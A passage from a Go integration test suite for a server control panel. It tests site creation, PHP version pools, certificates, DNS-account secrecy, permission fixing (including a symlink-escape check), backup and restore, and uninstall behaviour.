		t.Fatalf("expected L2 vendor repo allowed directly, got %d", l2Resp.StatusCode)
	}

	// Unconsented L3 community repo returns exact 409 REPO_CONSENT_REQUIRED
	l3PendingResp, l3PendingData := doJSON("POST", "/nodes/local/repos/check", csrf, map[string]any{"repo_id": "remi"})
	if l3PendingResp.StatusCode != http.StatusConflict {
		t.Fatalf("expected 409 REPO_CONSENT_REQUIRED for unconsented L3 repo, got %d (%v)", l3PendingResp.StatusCode, l3PendingData)
	}

	// Grant consent -> check succeeds
	consentResp, _ := doJSON("POST", "/nodes/local/repos/consent", csrf, map[string]any{"repo_id": "remi"})
	if consentResp.StatusCode != http.StatusOK {
		t.Fatalf("grant repo consent failed: %d", consentResp.StatusCode)
	}
	l3AllowedResp, _ := doJSON("POST", "/nodes/local/repos/check", csrf, map[string]any{"repo_id": "remi"})
	if l3AllowedResp.StatusCode != http.StatusOK {
		t.Fatalf("expected consented L3 repo allowed, got %d", l3AllowedResp.StatusCode)
	}

	// Switch repo_policy to distro_only -> blocks both L2 and L3
	_, _ = doJSON("POST", "/settings/panel", csrf, map[string]any{"repo_policy": "distro_only"})
	blockedL2Resp, _ := doJSON("POST", "/nodes/local/repos/check", csrf, map[string]any{"repo_id": "nginx-official"})
	if blockedL2Resp.StatusCode != http.StatusForbidden {
		t.Fatalf("expected 403 REPO_POLICY_BLOCKED under distro_only, got %d", blockedL2Resp.StatusCode)
	}
}

func TestM5WebsitesNginxCaddySwitchCertsAndDNSAccounts(t *testing.T) {
	h := setupTestHarness(t, 5*time.Second)
	baseURL := h.ts.URL + h.cfg.Server.Entry + "/api/v1"

	jar, _ := cookiejar.New(nil)
	browser := &http.Client{Jar: jar}

	doJSON := func(method, path, csrf string, payload any) (*http.Response, map[string]any) {
		var rdr io.Reader
		if payload != nil {
			b, _ := json.Marshal(payload)
			rdr = bytes.NewReader(b)
		}
		req, err := http.NewRequest(method, baseURL+path, rdr)
		if err != nil {
			t.Fatal(err)
		}
		if payload != nil {
			req.Header.Set("Content-Type", "application/json")
		}
		if csrf != "" {
			req.Header.Set(auth.HeaderCSRFToken, csrf)
		}
		resp, err := browser.Do(req)
		if err != nil {
			t.Fatal(err)
		}
		var out map[string]any
		_ = json.NewDecoder(resp.Body).Decode(&out)
		_ = resp.Body.Close()
		return resp, out
	}

	// Login
	loginResp, loginData := doJSON("POST", "/auth/login", "", map[string]string{
		"username": "admin",
		"password": "InitPass#2026",
	})
	if loginResp.StatusCode != http.StatusOK {
		t.Fatalf("login failed: %d", loginResp.StatusCode)
	}
	csrf := loginData["csrf_token"].(string)

	// 1. Verify daily cert-renew cron entry was synced on startup (§9.1)
	crontabBytes, err := os.ReadFile(filepath.Join(h.cfg.Paths.DataDir, "cron", "zeropanel.crontab"))
	if err != nil || !strings.Contains(string(crontabBytes), "cert-renew") {
		t.Fatalf("expected cert-renew in system crontab, err=%v content=%q", err, string(crontabBytes))
	}

	// 2. Create encrypted DNS account & verify secret is not leaked in list API
	dnsResp, dnsData := doJSON("POST", "/nodes/local/dns-accounts", csrf, map[string]any{
		"name":     "Primary CF",
		"provider": "cloudflare",
		"credentials": map[string]string{
			"api_token": "cf_super_secret_token_999",
		},
	})
	if dnsResp.StatusCode != http.StatusCreated {
		t.Fatalf("create DNS account failed: %d (%v)", dnsResp.StatusCode, dnsData)
	}
	_, dnsListData := doJSON("GET", "/nodes/local/dns-accounts", "", nil)
	rawDNSList, _ := json.Marshal(dnsListData)
	if strings.Contains(string(rawDNSList), "cf_super_secret_token_999") {
		t.Fatal("DNS API secret leaked in list response")
	}

	// 3. Issue unified certificate & deploy HTTPS static site + reverse proxy site on default Nginx
	certResp, certData := doJSON("POST", "/nodes/local/certs/self-signed", csrf, map[string]any{
		"name":    "Shop Cert",
		"domains": []string{"shop.example.com", "www.shop.example.com"},
	})
	if certResp.StatusCode != http.StatusCreated {
		t.Fatalf("create self-signed cert failed: %d (%v)", certResp.StatusCode, certData)
	}
	certID := int64(certData["item"].(map[string]any)["id"].(float64))

	site1Resp, site1Data := doJSON("POST", "/nodes/local/sites", csrf, map[string]any{
		"name":          "Shop Frontend",
		"domains":       []string{"shop.example.com", "www.shop.example.com"},
		"site_type":     "static",
		"cert_id":       certID,
		"force_https":   true,
		"custom_config": "add_header X-Frame-Options SAMEORIGIN;",
	})
	if site1Resp.StatusCode != http.StatusCreated {
		t.Fatalf("create static HTTPS site failed: %d (%v)", site1Resp.StatusCode, site1Data)
	}
	site1ID := int64(site1Data["item"].(map[string]any)["id"].(float64))

	// Duplicate domain must return exact 409 SITE_DOMAIN_EXISTS (§12)
	dupResp, dupData := doJSON("POST", "/nodes/local/sites", csrf, map[string]any{
		"domains":   []string{"shop.example.com"},
		"site_type": "static",
	})
	if dupResp.StatusCode != http.StatusConflict || dupData["error"].(map[string]any)["code"] != "SITE_DOMAIN_EXISTS" {
		t.Fatalf("expected 409 SITE_DOMAIN_EXISTS, got %d (%v)", dupResp.StatusCode, dupData)
	}

	// Reverse proxy site
	site2Resp, site2Data := doJSON("POST", "/nodes/local/sites", csrf, map[string]any{
		"name":           "Shop API",
		"domains":        []string{"api.shop.example.com"},
		"site_type":      "proxy",
		"proxy_upstream": "http://127.0.0.1:9001",
	})
	if site2Resp.StatusCode != http.StatusCreated {
		t.Fatalf("create proxy site failed: %d (%v)", site2Resp.StatusCode, site2Data)
	}

	// Verify rendered Nginx conf on disk
	ngConf1, err := os.ReadFile(filepath.Join(h.cfg.Paths.DataDir, "webserver", "nginx", "sites", fmt.Sprintf("%d.conf", site1ID)))
	if err != nil || !strings.Contains(string(ngConf1), "ssl_certificate") || !strings.Contains(string(ngConf1), "X-Frame-Options SAMEORIGIN") {
		t.Fatalf("unexpected rendered nginx site conf: err=%v\n%s", err, string(ngConf1))
	}

	// Deleting certificate in use by site must return 409 CERT_IN_USE
	delInUseCert, _ := doJSON("DELETE", fmt.Sprintf("/nodes/local/certs/%d", certID), csrf, nil)
	if delInUseCert.StatusCode != http.StatusConflict {
		t.Fatalf("expected 409 CERT_IN_USE deleting bound cert, got %d", delInUseCert.StatusCode)
	}

	// 4. Switch active Web server engine from Nginx -> Caddy and verify full re-render from SQLite (§9.2)
	_ = h.store.SetSetting(context.Background(), "dev_plugin_caddy", "1")
	switchResp, switchData := doJSON("POST", "/nodes/local/webserver/select", csrf, map[string]string{"engine": "caddy"})
	if switchResp.StatusCode != http.StatusOK {
		t.Fatalf("switch engine to caddy failed: %d (%v)", switchResp.StatusCode, switchData)
	}
	caddyJSON, err := os.ReadFile(filepath.Join(h.cfg.Paths.DataDir, "webserver", "caddy", "zeropanel.json"))
	if err != nil || !strings.Contains(string(caddyJSON), "shop.example.com") || !strings.Contains(string(caddyJSON), "127.0.0.1:9001") {
		t.Fatalf("expected Caddy JSON rendered with both sites after engine switch: err=%v\n%s", err, string(caddyJSON))
	}
}

func TestM6PHPMultiVersionCoexistenceSiteUserIsolationAndPermFix(t *testing.T) {
	h := setupTestHarness(t, 5*time.Second)
	baseURL := h.ts.URL + h.cfg.Server.Entry + "/api/v1"

	jar, _ := cookiejar.New(nil)
	browser := &http.Client{Jar: jar}

	doJSON := func(method, path, csrf string, payload any) (*http.Response, map[string]any) {
		var rdr io.Reader
		if payload != nil {
			b, _ := json.Marshal(payload)
			rdr = bytes.NewReader(b)
		}
		req, err := http.NewRequest(method, baseURL+path, rdr)
		if err != nil {
			t.Fatal(err)
		}
		if payload != nil {
			req.Header.Set("Content-Type", "application/json")
		}
		if csrf != "" {
			req.Header.Set(auth.HeaderCSRFToken, csrf)
		}
		resp, err := browser.Do(req)
		if err != nil {
			t.Fatal(err)
		}
		var out map[string]any
		_ = json.NewDecoder(resp.Body).Decode(&out)
		_ = resp.Body.Close()
		return resp, out
	}

	waitTaskSuccess := func(taskID string) {
		t.Helper()
		deadline := time.Now().Add(5 * time.Second)
		for time.Now().Before(deadline) {
			_, td := doJSON("GET", "/tasks/"+taskID, "", nil)
			tObj, _ := td["task"].(map[string]any)
			st, _ := tObj["status"].(string)
			if st == "success" {
				return
			}
			if st == "failed" || st == "interrupted" {
				t.Fatalf("async task %s failed: %v (logs=%v)", taskID, tObj["error_msg"], td["logs"])
			}
			time.Sleep(40 * time.Millisecond)
		}
		t.Fatalf("timed out waiting for task %s", taskID)
	}

	// Login
	loginResp, loginData := doJSON("POST", "/auth/login", "", map[string]string{
		"username": "admin",
		"password": "InitPass#2026",
	})
	if loginResp.StatusCode != http.StatusOK {
		t.Fatalf("login failed: %d", loginResp.StatusCode)
	}
	csrf := loginData["csrf_token"].(string)

	// 1. Install PHP 8.2 without L3 repo consent -> must return 409 REPO_CONSENT_REQUIRED (§8.1.1 & §9.3)
	verListResp, verListData := doJSON("GET", "/nodes/local/php/versions", "", nil)
	if verListResp.StatusCode != http.StatusOK {
		t.Fatalf("list php versions failed: %d", verListResp.StatusCode)
	}
	items, _ := verListData["items"].([]any)
	if len(items) < 5 {
		t.Fatalf("expected >= 5 PHP series in catalog, got %d", len(items))
	}

	noConsentResp, noConsentData := doJSON("POST", "/nodes/local/php/8.2/install", csrf, map[string]any{})
	if noConsentResp.StatusCode != http.StatusConflict || noConsentData["error"].(map[string]any)["code"] != "REPO_CONSENT_REQUIRED" {
		t.Fatalf("expected 409 REPO_CONSENT_REQUIRED installing PHP 8.2 without consent, got %d (%v)", noConsentResp.StatusCode, noConsentData)
	}
	errDetail := noConsentData["error"].(map[string]any)["detail"].(map[string]any)
	reqReposRaw, _ := errDetail["required_repos"].([]any)
	var acceptRepos []string
	for _, r := range reqReposRaw {
		acceptRepos = append(acceptRepos, r.(string))
	}
	if len(acceptRepos) == 0 {
		t.Fatalf("expected non-empty required_repos in 409 detail, got %v", errDetail)
	}

	// Approve L3 repo consent and install both PHP 8.2 and PHP 8.3 concurrently/coexisting!
	inst82Resp, inst82Data := doJSON("POST", "/nodes/local/php/8.2/install", csrf, map[string]any{
		"accept_repos": acceptRepos,
	})
	if inst82Resp.StatusCode != http.StatusAccepted {
		t.Fatalf("install PHP 8.2 failed: %d (%v)", inst82Resp.StatusCode, inst82Data)
	}
	waitTaskSuccess(inst82Data["task_id"].(string))

	inst83Resp, inst83Data := doJSON("POST", "/nodes/local/php/8.3/install", csrf, map[string]any{})
	if inst83Resp.StatusCode != http.StatusAccepted {
		t.Fatalf("install PHP 8.3 after consent failed: %d (%v)", inst83Resp.StatusCode, inst83Data)
	}
	waitTaskSuccess(inst83Data["task_id"].(string))

	// Install extension & update php.ini on 8.3
	extResp, extData := doJSON("POST", "/nodes/local/php/8.3/extensions", csrf, map[string]any{
		"extension": "redis",
		"action":    "install",
	})
	if extResp.StatusCode != http.StatusAccepted {
		t.Fatalf("install redis extension failed: %d (%v)", extResp.StatusCode, extData)
	}
	waitTaskSuccess(extData["task_id"].(string))

	iniResp, iniData := doJSON("PUT", "/nodes/local/php/8.3/ini", csrf, map[string]any{
		"ini_overrides": map[string]string{
			"memory_limit":        "384M",
			"upload_max_filesize": "128M",
		},
	})
	if iniResp.StatusCode != http.StatusOK {
		t.Fatalf("update php 8.3 ini failed: %d (%v)", iniResp.StatusCode, iniData)
	}

	// 2. Hard security rejection of privileged / web-server / panel users (§9.3.1)
	for _, forbiddenUser := range []string{"root", "nginx", "www-data", "caddy", "zeropanel"} {
		badResp, badData := doJSON("POST", "/nodes/local/sites", csrf, map[string]any{
			"domains":     []string{"bad-" + forbiddenUser + ".example.com"},
			"site_type":   "php",
			"php_version": "8.3",
			"site_user":   forbiddenUser,
		})
		if badResp.StatusCode != http.StatusBadRequest {
			t.Fatalf("expected 400 rejecting forbidden site_user %q, got %d (%v)", forbiddenUser, badResp.StatusCode, badData)
		}
	}

	// 3. Create PHP 8.2 Site A + PHP 8.3 Site B (isolated users) + PHP 8.3 Site C (shared user)
	siteAResp, siteAData := doJSON("POST", "/nodes/local/sites", csrf, map[string]any{
		"name":             "Blog 8.2",
		"domains":          []string{"blog.example.com"},
		"site_type":        "php",
		"php_version":      "8.2",
		"fpm_max_children": 12,
		"writable_dirs":    []string{"wp-content/uploads, cache"},
	})
	if siteAResp.StatusCode != http.StatusCreated {
		t.Fatalf("create PHP 8.2 site A failed: %d (%v)", siteAResp.StatusCode, siteAData)
	}
	siteAObj := siteAData["item"].(map[string]any)
	siteAID := int64(siteAObj["id"].(float64))
	siteARoot := siteAObj["root_dir"].(string)
	if siteAObj["site_user"] != "zp_blog_example_com" {
		t.Fatalf("expected default isolated user zp_blog_example_com, got %v", siteAObj["site_user"])
	}

	siteBResp, siteBData := doJSON("POST", "/nodes/local/sites", csrf, map[string]any{
		"name":        "CMS 8.3",
		"domains":     []string{"cms.example.com"},
		"site_type":   "php",
		"php_version": "8.3",
	})
	if siteBResp.StatusCode != http.StatusCreated {
		t.Fatalf("create PHP 8.3 site B failed: %d (%v)", siteBResp.StatusCode, siteBData)
	}
	siteBID := int64(siteBData["item"].(map[string]any)["id"].(float64))

	siteCResp, siteCData := doJSON("POST", "/nodes/local/sites", csrf, map[string]any{
		"name":        "Forum Shared User",
		"domains":     []string{"forum.example.com"},
		"site_type":   "php",
		"php_version": "8.3",
		"site_user":   "zp_cms_example_com",
	})
	if siteCResp.StatusCode != http.StatusCreated {
		t.Fatalf("create PHP 8.3 shared-user site C failed: %d (%v)", siteCResp.StatusCode, siteCData)
	}
	siteCID := int64(siteCData["item"].(map[string]any)["id"].(float64))

	// Verify 8.2 and 8.3 FPM ondemand pools coexist simultaneously on disk
	pool82Path := filepath.Join(h.cfg.Paths.DataDir, "php", "8.2", "pool.d", fmt.Sprintf("zp-site-%d.conf", siteAID))
	pool83BPath := filepath.Join(h.cfg.Paths.DataDir, "php", "8.3", "pool.d", fmt.Sprintf("zp-site-%d.conf", siteBID))
	pool82Bytes, err := os.ReadFile(pool82Path)
	if err != nil || !strings.Contains(string(pool82Bytes), "pm = ondemand") || !strings.Contains(string(pool82Bytes), "user = zp_blog_example_com") {
		t.Fatalf("expected PHP 8.2 FPM pool for site A, err=%v content=%q", err, string(pool82Bytes))
	}
	if _, err := os.Stat(pool83BPath); err != nil {
		t.Fatalf("expected PHP 8.3 FPM pool for site B to coexist: %v", err)
	}

	// Verify Nginx fastcgi_pass points to isolated Unix socket site-<id>.sock
	ngSiteAConf, err := os.ReadFile(filepath.Join(h.cfg.Paths.DataDir, "webserver", "nginx", "sites", fmt.Sprintf("%d.conf", siteAID)))
	if err != nil || !strings.Contains(string(ngSiteAConf), fmt.Sprintf("site-%d.sock", siteAID)) {
		t.Fatalf("expected Nginx conf to proxy to site-%d.sock, err=%v\n%s", siteAID, err, string(ngSiteAConf))
	}

	// 4. Uninstalling PHP 8.2 while Site A uses it must return 409 PHP_IN_USE
	delInUsePHP, delInUseData := doJSON("DELETE", "/nodes/local/php/8.2", csrf, nil)
	if delInUsePHP.StatusCode != http.StatusConflict || delInUseData["error"].(map[string]any)["code"] != "PHP_IN_USE" {
		t.Fatalf("expected 409 PHP_IN_USE uninstalling active PHP 8.2, got %d (%v)", delInUsePHP.StatusCode, delInUseData)
	}

	// 5. Switch Site A from PHP 8.2 -> PHP 8.3 live: old pool deleted in 8.2, new pool created in 8.3!
	swResp, swData := doJSON("PUT", fmt.Sprintf("/nodes/local/sites/%d", siteAID), csrf, map[string]any{
		"name":             "Blog Switched 8.3",
		"domains":          []string{"blog.example.com"},
		"site_type":        "php",
		"root_dir":         siteARoot,
		"php_version":      "8.3",
		"site_user":        "zp_blog_example_com",
		"fpm_max_children": 16,
	})
	if swResp.StatusCode != http.StatusOK {
		t.Fatalf("switch Site A PHP version 8.2->8.3 failed: %d (%v)", swResp.StatusCode, swData)
	}
	if _, err := os.Stat(pool82Path); !os.IsNotExist(err) {
		t.Fatalf("expected stale PHP 8.2 pool %s removed after version switch", pool82Path)
	}
	pool83APath := filepath.Join(h.cfg.Paths.DataDir, "php", "8.3", "pool.d", fmt.Sprintf("zp-site-%d.conf", siteAID))
	if _, err := os.Stat(pool83APath); err != nil {
		t.Fatalf("expected new PHP 8.3 pool %s created after version switch: %v", pool83APath, err)
	}

	// Now PHP 8.2 has 0 sites and can be uninstalled cleanly
	uninst82Resp, uninst82Data := doJSON("DELETE", "/nodes/local/php/8.2", csrf, nil)
	if uninst82Resp.StatusCode != http.StatusAccepted {
		t.Fatalf("uninstall unused PHP 8.2 failed: %d (%v)", uninst82Resp.StatusCode, uninst82Data)
	}
	waitTaskSuccess(uninst82Data["task_id"].(string))

	// 6. Shared site user lifecycle: deleting Site B keeps zp_cms_example_com (still used by Site C); deleting Site C recycles it!
	_, _ = doJSON("DELETE", fmt.Sprintf("/nodes/local/sites/%d", siteBID), csrf, nil)
	_, usersAfterB := doJSON("GET", "/nodes/local/site-users", "", nil)
	rawUsersAfterB, _ := json.Marshal(usersAfterB)
	if !strings.Contains(string(rawUsersAfterB), "zp_cms_example_com") {
		t.Fatalf("expected shared user zp_cms_example_com retained while Site C uses it, got %s", string(rawUsersAfterB))
	}

	_, _ = doJSON("DELETE", fmt.Sprintf("/nodes/local/sites/%d", siteCID), csrf, nil)
	_, usersAfterC := doJSON("GET", "/nodes/local/site-users", "", nil)
	rawUsersAfterC, _ := json.Marshal(usersAfterC)
	if strings.Contains(string(rawUsersAfterC), "zp_cms_example_com") {
		t.Fatalf("expected zp_cms_example_com recycled after last referencing site deleted, got %s", string(rawUsersAfterC))
	}

	// 7. Site permission preview & one-click fix (must fix 0777 -> 0640 and skip symlinks!)
	indexPHP := filepath.Join(siteARoot, "index.php")
	if err := os.Chmod(indexPHP, 0o777); err != nil {
		t.Fatal(err)
	}
	outsideFile := filepath.Join(h.fileRoot, "outside-secret.txt")
	_ = os.WriteFile(outsideFile, []byte("secret"), 0o600)
	_ = os.Symlink(outsideFile, filepath.Join(siteARoot, "evil-link.txt"))

	prevPermResp, prevPermData := doJSON("GET", fmt.Sprintf("/nodes/local/sites/%d/permissions/preview", siteAID), "", nil)
	if prevPermResp.StatusCode != http.StatusOK {
		t.Fatalf("permissions preview failed: %d (%v)", prevPermResp.StatusCode, prevPermData)
	}
	repBefore := prevPermData["report"].(map[string]any)
	if int(repBefore["mismatched_mode"].(float64)) < 1 {
		t.Fatalf("expected mismatched_mode >= 1 after chmod 0777, got %v", repBefore)
	}

	fixPermResp, fixPermData := doJSON("POST", fmt.Sprintf("/nodes/local/sites/%d/permissions/fix", siteAID), csrf, map[string]any{})
	if fixPermResp.StatusCode != http.StatusOK {
		t.Fatalf("permissions fix failed: %d (%v)", fixPermResp.StatusCode, fixPermData)
	}
	repFixed := fixPermData["report"].(map[string]any)
	if int(repFixed["fixed_count"].(float64)) < 1 {
		t.Fatalf("expected fixed_count >= 1, got %v", repFixed)
	}
	stIdx, err := os.Stat(indexPHP)
	if err != nil || stIdx.Mode().Perm() != 0o640 {
		t.Fatalf("expected index.php mode restored to 0640, got %v (err=%v)", stIdx.Mode().Perm(), err)
	}
	stOutside, err := os.Stat(outsideFile)
	if err != nil || stOutside.Mode().Perm() != 0o600 {
		t.Fatalf("symlink target outside site root must NOT be modified! got mode %v", stOutside.Mode().Perm())
	}
}

func TestM7LifecycleBackupRestoreUpdateCheckAndUninstall(t *testing.T) {
	h := setupTestHarness(t, 5*time.Second)
	baseURL := h.ts.URL + h.cfg.Server.Entry + "/api/v1"

	jar, _ := cookiejar.New(nil)
	browser := &http.Client{Jar: jar}

	doJSON := func(method, path, csrf string, payload any) (*http.Response, map[string]any) {
		var rdr io.Reader
		if payload != nil {
			b, _ := json.Marshal(payload)
			rdr = bytes.NewReader(b)
		}
		req, err := http.NewRequest(method, baseURL+path, rdr)
		if err != nil {
			t.Fatal(err)
		}
		if payload != nil {
			req.Header.Set("Content-Type", "application/json")
		}
		if csrf != "" {
			req.Header.Set(auth.HeaderCSRFToken, csrf)
		}
		resp, err := browser.Do(req)
		if err != nil {
			t.Fatal(err)
		}
		var out map[string]any
		_ = json.NewDecoder(resp.Body).Decode(&out)
		_ = resp.Body.Close()
		return resp, out
	}

	loginResp, loginData := doJSON("POST", "/auth/login", "", map[string]string{
		"username": "admin",
		"password": "InitPass#2026",
	})
	if loginResp.StatusCode != http.StatusOK {
		t.Fatalf("login failed: %d", loginResp.StatusCode)
	}
	csrf := loginData["csrf_token"].(string)

	// 1. Sensitive lifecycle endpoints MUST require secondary verification once 10m window expires (§11)
	sessions, _ := h.store.ListSessionsByUser(context.Background(), 1)
	if len(sessions) != 1 {
		t.Fatalf("expected 1 session, got %d", len(sessions))
	}
	_ = h.store.UpdateSessionReverified(context.Background(), sessions[0].ID, time.Now().Add(-15*time.Minute))

	for _, ep := range []string{"/lifecycle/backups", "/lifecycle/backups/restore", "/lifecycle/uninstall"} {
		deniedResp, deniedData := doJSON("POST", ep, csrf, map[string]any{})
		if deniedResp.StatusCode != http.StatusForbidden || deniedData["error"].(map[string]any)["code"] != "REVERIFY_REQUIRED" {
			t.Fatalf("expected 403 REVERIFY_REQUIRED on %s before reverify, got %d (%v)", ep, deniedResp.StatusCode, deniedData)
		}
	}

	revResp, _ := doJSON("POST", "/auth/reverify", csrf, map[string]string{"password": "InitPass#2026"})
	if revResp.StatusCode != http.StatusOK {
		t.Fatalf("reverify failed: %d", revResp.StatusCode)
	}

	// 2. Configure scheduled auto-backup & verify synced to system crontab (§10.6)
	schedResp, schedData := doJSON("PUT", "/lifecycle/backups/schedule", csrf, map[string]any{
		"enabled":    true,
		"schedule":   "45 3 * * *",
		"keep_count": 5,
	})
	if schedResp.StatusCode != http.StatusOK {
		t.Fatalf("save backup schedule failed: %d (%v)", schedResp.StatusCode, schedData)
	}
	cronFile := filepath.Join(h.cfg.Paths.DataDir, "cron", "zeropanel.crontab")
	cronRaw, err := os.ReadFile(cronFile)
	if err != nil || !strings.Contains(string(cronRaw), "backup --keep 5") {
		t.Fatalf("expected scheduled backup command in crontab, err=%v content=%q", err, string(cronRaw))
	}

	// 3. Create baseline site, generate encrypted panel backup via async task, download & upload, mutate DB, then restore!
	baseSiteResp, _ := doJSON("POST", "/nodes/local/sites", csrf, map[string]any{
		"name":      "KeepMe",
		"domains":   []string{"keepme.example.com"},
		"site_type": "static",
	})
	if baseSiteResp.StatusCode != http.StatusCreated {
		t.Fatalf("create baseline site failed: %d", baseSiteResp.StatusCode)
	}

	bkpResp, bkpData := doJSON("POST", "/lifecycle/backups", csrf, map[string]any{
		"password":   "VaultKey#99",
		"keep_count": 5,
	})
	if bkpResp.StatusCode != http.StatusAccepted {
		t.Fatalf("trigger backup failed: %d (%v)", bkpResp.StatusCode, bkpData)
	}
	taskID := bkpData["task_id"].(string)
	deadline := time.Now().Add(5 * time.Second)
	for time.Now().Before(deadline) {
		_, td := doJSON("GET", "/tasks/"+taskID, "", nil)
		st, _ := td["task"].(map[string]any)["status"].(string)
		if st == "success" {
			break
		}
		if st == "failed" {
			t.Fatalf("backup task failed: %v", td)
		}
		time.Sleep(40 * time.Millisecond)
	}

	_, listBkpData := doJSON("GET", "/lifecycle/backups", "", nil)
	bkpItems := listBkpData["items"].([]any)
	if len(bkpItems) != 1 {
		t.Fatalf("expected 1 backup archive, got %d", len(bkpItems))
	}
	bkpName := bkpItems[0].(map[string]any)["name"].(string)

	// Download backup archive through Gateway -> Core
	dlReq, _ := http.NewRequest("GET", baseURL+"/lifecycle/backups/"+bkpName+"/download", nil)
	dlResp, err := browser.Do(dlReq)
	if err != nil || dlResp.StatusCode != http.StatusOK {
		t.Fatalf("download backup failed: status=%v err=%v", dlResp.StatusCode, err)
	}
	dlBytes, _ := io.ReadAll(dlResp.Body)
	_ = dlResp.Body.Close()
	if len(dlBytes) < 128 {
		t.Fatalf("downloaded backup archive unexpectedly small: %d bytes", len(dlBytes))
	}

	// Upload archive under a new name
	uploadedName := "zeropanel-backup-uploaded-copy.tar.gz.enc"
	upReq, _ := http.NewRequest("POST", baseURL+"/lifecycle/backups/upload?name="+uploadedName, bytes.NewReader(dlBytes))
	upReq.Header.Set("Content-Type", "application/octet-stream")
	upReq.Header.Set(auth.HeaderCSRFToken, csrf)
	upResp, err := browser.Do(upReq)
	if err != nil || upResp.StatusCode != http.StatusCreated {
		t.Fatalf("upload backup failed: status=%v err=%v", upResp.StatusCode, err)
	}
	_ = upResp.Body.Close()

	// Create an extra site AFTER backup, then restore from uploaded archive -> extra site must vanish!
	_, _ = doJSON("POST", "/nodes/local/sites", csrf, map[string]any{
		"name":      "EphemeralSite",
		"domains":   []string{"ephemeral.example.com"},
		"site_type": "static",
	})
	restResp, restData := doJSON("POST", "/lifecycle/backups/restore", csrf, map[string]any{
		"name":     uploadedName,
		"password": "VaultKey#99",
	})
	if restResp.StatusCode != http.StatusOK {
		t.Fatalf("restore backup via API failed: %d (%v)", restResp.StatusCode, restData)
	}

	_, sitesAfterRestore := doJSON("GET", "/nodes/local/sites", "", nil)
	rawSitesAfter, _ := json.Marshal(sitesAfterRestore)
	if !strings.Contains(string(rawSitesAfter), "keepme.example.com") || strings.Contains(string(rawSitesAfter), "ephemeral.example.com") {
		t.Fatalf("unexpected sites after restore: %s", string(rawSitesAfter))
	}

	// 4. Explicit on-demand Update Check against mock release manifest server (§10.5)
	platKey := runtime.GOOS + "-" + runtime.GOARCH
	mfSrv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		_ = json.NewEncoder(w).Encode(map[string]any{
			"stable": map[string]any{
				"version":      "0.2.0",
				"published_at": "2026-12-06T00:00:00Z",
				"notes":        "M7 lifecycle release",
				"assets": map[string]any{
					platKey: map[string]string{
						"url":     "https://releases.zeropanel.dev/v0.2.0/zp",
						"sha256":  "0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef",
						"minisig": "untrusted comment: test\nRWRCSw==\ntrusted comment: test\nAAAA\n",
					},
				},
			},
		})
	}))
	defer mfSrv.Close()

	chkResp, chkData := doJSON("POST", "/lifecycle/update/check", csrf, map[string]any{
		"channel":      "stable",
		"manifest_url": mfSrv.URL,
	})
	if chkResp.StatusCode != http.StatusOK || chkData["has_update"] != true || chkData["latest_version"] != "0.2.0" {
		t.Fatalf("unexpected update check result: %d (%v)", chkResp.StatusCode, chkData)
	}

	// 5. Safe decoupled Uninstall (Purge=false, CronMode=comment): comments out cron jobs while keeping sites & data intact (§10.7)
	// Re-reverify because restore reverted session table to snapshot before reverify? Wait: backup was taken AFTER reverify!
	uninstResp, uninstData := doJSON("POST", "/lifecycle/uninstall", csrf, map[string]any{
		"purge":     false,
		"cron_mode": "comment",
	})
	if uninstResp.StatusCode != http.StatusAccepted {
		t.Fatalf("uninstall API failed: %d (%v)", uninstResp.StatusCode, uninstData)
	}
	cronAfterUninst, err := os.ReadFile(cronFile)
	if err != nil || !strings.Contains(string(cronAfterUninst), "# [disabled on zeropanel uninstall]") {
		t.Fatalf("expected crontab entries commented out after uninstall, err=%v:\n%s", err, string(cronAfterUninst))
	}
	if _, err := os.Stat(filepath.Join(h.cfg.Paths.DataDir, "www", "keepme.example.com", "index.html")); err != nil {
		t.Fatalf("deployed website files must remain untouched after panel uninstall: %v", err)
	}
}

func TestM8RecipeEngineDatabasesUsersBackupsAndRedis(t *testing.T) {
	h := setupTestHarness(t, 5*time.Second)
	baseURL := h.ts.URL + h.cfg.Server.Entry + "/api/v1"

	jar, _ := cookiejar.New(nil)
	browser := &http.Client{Jar: jar}

	doJSON := func(method, path, csrf string, payload any) (*http.Response, map[string]any) {
		var rdr io.Reader
		if payload != nil {
			b, _ := json.Marshal(payload)
			rdr = bytes.NewReader(b)
		}
		req, err := http.NewRequest(method, baseURL+path, rdr)
		if err != nil {
			t.Fatal(err)
		}
		if payload != nil {
			req.Header.Set("Content-Type", "application/json")
		}
		if csrf != "" {
			req.Header.Set(auth.HeaderCSRFToken, csrf)
		}
		resp, err := browser.Do(req)
		if err != nil {
			t.Fatal(err)
		}
		var out map[string]any
		_ = json.NewDecoder(resp.Body).Decode(&out)
		_ = resp.Body.Close()
		return resp, out
	}

	waitTask := func(taskID string) {
		t.Helper()
		deadline := time.Now().Add(5 * time.Second)
		for time.Now().Before(deadline) {
			_, td := doJSON("GET", "/tasks/"+taskID, "", nil)
			tObj, _ := td["task"].(map[string]any)
			st, _ := tObj["status"].(string)
			if st == "success" {
				return
			}
			if st == "failed" || st == "interrupted" {
				t.Fatalf("task %s failed: %v (logs=%v)", taskID, tObj["error_msg"], td["logs"])
			}
			time.Sleep(40 * time.Millisecond)
		}
		t.Fatalf("timed out waiting for task %s", taskID)
	}

	loginResp, loginData := doJSON("POST", "/auth/login", "", map[string]string{
		"username": "admin",
		"password": "InitPass#2026",
	})
	if loginResp.StatusCode != http.StatusOK {
		t.Fatalf("login failed: %d", loginResp.StatusCode)
	}
	csrf := loginData["csrf_token"].(string)

	// 1. Dynamic YAML recipe import without code modification (§14)
	impResp, impData := doJSON("POST", "/nodes/local/apps/recipes/import", csrf, map[string]string{
		"recipe_yaml": `
id: beanstalkd
name: Beanstalkd Queue
version: "1.13"
category: queue
params:
  - key: port
    default: "11300"
sources:
  - when: {}
    type: pkg
    packages: [beanstalkd]
    service: beanstalkd
    config_path: /etc/beanstalkd.conf
config:
  inline: "PORT={{.port}}\n"
`,
	})
	if impResp.StatusCode != http.StatusCreated {
		t.Fatalf("import custom YAML recipe failed: %d (%v)", impResp.StatusCode, impData)
	}

	_, appsList := doJSON("GET", "/nodes/local/apps", "", nil)
	rawApps, _ := json.Marshal(appsList)
	for _, id := range []string{"mariadb", "postgresql", "redis", "beanstalkd"} {
		if !strings.Contains(string(rawApps), `"`+id+`"`) {
			t.Fatalf("expected %s in /apps catalog, got %s", id, string(rawApps))
		}
	}

	// 2. Install MariaDB (11.4 LTS), PostgreSQL (17), and Redis (default 7.2) via declarative multi-version recipe engine
	installMatrix := []struct {
		id     string
		params map[string]string
	}{
